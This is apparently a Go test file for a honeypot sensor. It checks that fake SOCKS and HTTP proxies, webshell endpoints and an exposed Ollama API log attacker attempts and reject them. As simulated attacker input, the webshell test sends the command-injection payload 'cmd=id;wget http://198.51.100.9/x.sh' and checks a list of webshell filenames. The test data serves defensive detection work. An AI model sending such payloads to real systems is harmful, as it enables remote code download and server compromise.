package honeypot

import (
	"bufio"
	"io"
	"net/http"
	"strings"
	"testing"
	"time"
)

// SOCKS5 ohne Anmeldung: Ziel wird erfasst und abgelehnt.
func TestSensorSOCKS5(t *testing.T) {
	sensorPlainNoDelay(t)
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcSOCKS, p, ""}}})

	c := tdsTestDial(t, p)
	if _, err := c.Write([]byte{5, 1, 0}); err != nil {
		t.Fatal(err)
	}
	b := make([]byte, 2)
	if _, err := io.ReadFull(c, b); err != nil || b[0] != 5 || b[1] != 0 {
		t.Fatalf("methode: %v %v", b, err)
	}
	req := append([]byte{5, 1, 0, 3, byte(len("example.org"))}, "example.org"...)
	if _, err := c.Write(append(req, 0x01, 0xbb)); err != nil {
		t.Fatal(err)
	}
	rep := make([]byte, 10)
	if _, err := io.ReadFull(c, rep); err != nil || rep[0] != 5 || rep[1] != 2 {
		t.Fatalf("antwort: %v %v", rep, err)
	}
	e := rec.wait(t, sensorKind(KindProxyAbuse))
	if e.Service != SvcSOCKS || e.Detail != "socks5 connect example.org:443" {
		t.Fatalf("%+v", e)
	}

	// mit Benutzername/Passwort: Zugangsdaten erfassen, ablehnen
	c = tdsTestDial(t, p)
	_, _ = c.Write([]byte{5, 1, 2})
	if _, err := io.ReadFull(c, b); err != nil || b[1] != 2 {
		t.Fatalf("methode 2: %v %v", b, err)
	}
	_, _ = c.Write(append(append([]byte{1, 5}, "admin"...), append([]byte{6}, "geheim"...)...))
	if _, err := io.ReadFull(c, b); err != nil || b[0] != 1 || b[1] == 0 {
		t.Fatalf("anmeldung: %v %v", b, err)
	}
	e = rec.wait(t, sensorKind(KindProxyBrute))
	if e.Username != "admin" || e.Password != "geheim" {
		t.Fatalf("%+v", e)
	}
}

// SOCKS4a mit Namen, und ein fremdes Protokoll auf dem Port.
func TestSensorSOCKS4(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcSOCKS, p, ""}}})

	c := tdsTestDial(t, p)
	req := append([]byte{4, 1, 0, 80, 0, 0, 0, 1}, "bot\x00example.net\x00"...)
	if _, err := c.Write(req); err != nil {
		t.Fatal(err)
	}
	rep := make([]byte, 8)
	if _, err := io.ReadFull(c, rep); err != nil || rep[1] != 0x5b {
		t.Fatalf("antwort: %v %v", rep, err)
	}
	e := rec.wait(t, sensorKind(KindProxyAbuse))
	if e.Detail != "socks4 connect example.net:80" || e.Username != "bot" {
		t.Fatalf("%+v", e)
	}

	c = tdsTestDial(t, p)
	_, _ = io.WriteString(c, "GET / HTTP/1.0\r\n\r\n")
	e = rec.wait(t, func(e Event) bool { return e.Kind == KindProbe && e.Detail == "socks: other protocol" })
	if !strings.HasPrefix(string(e.Payload), "GET / HTTP/1.0") {
		t.Fatalf("%+v", e)
	}
}

// Offener HTTP-Proxy: CONNECT und vollstaendige Adressen werden mit 407 abgelehnt, das Ziel steht im Detail.
func TestSensorHTTPProxy(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, "proxy"}}})

	say := func(raw string) string {
		t.Helper()
		c := tdsTestDial(t, p)
		_ = c.SetDeadline(time.Now().Add(5 * time.Second))
		if _, err := io.WriteString(c, raw); err != nil {
			t.Fatal(err)
		}
		line, err := bufio.NewReader(c).ReadString('\n')
		if err != nil {
			t.Fatal(err)
		}
		return line
	}
	if line := say("CONNECT example.org:443 HTTP/1.1\r\nHost: example.org:443\r\n\r\n"); !strings.Contains(line, " 407 ") {
		t.Fatalf("CONNECT: %q", line)
	}
	e := rec.wait(t, func(e Event) bool { return e.Method == "CONNECT" })
	if e.Kind != KindProxyAbuse || !strings.Contains(e.Detail, "target=example.org:443") {
		t.Fatalf("%+v", e)
	}
	if line := say("GET http://example.net/ip?x=1 HTTP/1.1\r\nHost: example.net\r\n\r\n"); !strings.Contains(line, " 407 ") {
		t.Fatalf("GET absolut: %q", line)
	}
	e = rec.wait(t, func(e Event) bool { return e.Method == "GET" && e.Kind == KindProxyAbuse })
	if !strings.Contains(e.Detail, "target=example.net:80") || strings.Contains(e.Detail, "x=1") {
		t.Fatalf("%+v", e)
	}
	// Anmeldung am Proxy (admin:1234)
	say("CONNECT example.org:443 HTTP/1.1\r\nHost: example.org:443\r\nProxy-Authorization: Basic YWRtaW46MTIzNA==\r\n\r\n")
	e = rec.wait(t, sensorKind(KindProxyBrute))
	if e.Username != "admin" || e.Password != "1234" {
		t.Fatalf("%+v", e)
	}
}

// Fremde Webshell: leere Erfolgsantwort, Befehle werden erfasst.
func TestSensorWebshell(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, ""}}})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)

	code, body, _ := sensorGet(t, cl, "GET", base+"/wp-content/uploads/wso.php", "x", "", nil)
	if code != 200 || body != "" {
		t.Fatalf("GET: %d %q", code, body)
	}
	e := rec.wait(t, func(e Event) bool { return strings.HasSuffix(e.Path, "/wso.php") })
	if e.Kind != KindHTTPUpload || !strings.Contains(e.Detail, "webshell=wso.php") {
		t.Fatalf("%+v", e)
	}
	code, body, _ = sensorGet(t, cl, "POST", base+"/shell.php", "x", "cmd=id;wget http://198.51.100.9/x.sh", map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
	if code != 200 || body != "" {
		t.Fatalf("POST: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return e.Method == "POST" })
	if !strings.HasPrefix(e.Kind, KindHTTPExploit) || !strings.Contains(e.Detail, "webshell=shell.php") || !strings.Contains(string(e.Payload), "wget") {
		t.Fatalf("%+v", e)
	}
	for path, want := range map[string]string{"/a/b/alfa.php": "alfa.php", "/shell.php.bak": "", "/index.php": "", "/C99.PHP": "c99.php"} {
		if got := sensorWebshell(path); got != want {
			t.Errorf("%s: %q, want %q", path, got, want)
		}
	}
}

// Offener KI-Server: Lesen wird beantwortet, Benutzung als Exploit erfasst und mit einem Fehler der API abgelehnt.
func TestSensorOllama(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, "ollama"}}})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)

	code, body, h := sensorGet(t, cl, "GET", base+"/", "x", "", nil)
	if code != 200 || body != "Ollama is running" || h.Get("Server") != "" {
		t.Fatalf("/: %d %q %v", code, body, h)
	}
	code, body, _ = sensorGet(t, cl, "GET", base+"/api/tags", "x", "", nil)
	if code != 200 || !strings.Contains(body, `"models":[{"name":"llama3.2:latest"`) {
		t.Fatalf("tags: %d %q", code, body)
	}
	e := rec.wait(t, func(e Event) bool { return e.Path == "/api/tags" })
	if e.Kind != KindHTTPScan || strings.Contains(e.Detail, "ai=") {
		t.Fatalf("%+v", e)
	}
	code, body, _ = sensorGet(t, cl, "POST", base+"/api/generate", "x", `{"model":"llama3.2","prompt":"hi"}`, map[string]string{"Content-Type": "application/json"})
	if code != 500 || !strings.Contains(body, `"error"`) {
		t.Fatalf("generate: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return e.Path == "/api/generate" })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "ai=api/generate") || !strings.Contains(string(e.Payload), "prompt") {
		t.Fatalf("%+v", e)
	}
	code, body, _ = sensorGet(t, cl, "POST", base+"/v1/chat/completions", "x", `{"model":"x","messages":[]}`, map[string]string{"Content-Type": "application/json"})
	if code != 500 || !strings.Contains(body, `"type":"api_error"`) {
		t.Fatalf("v1: %d %q", code, body)
	}
}
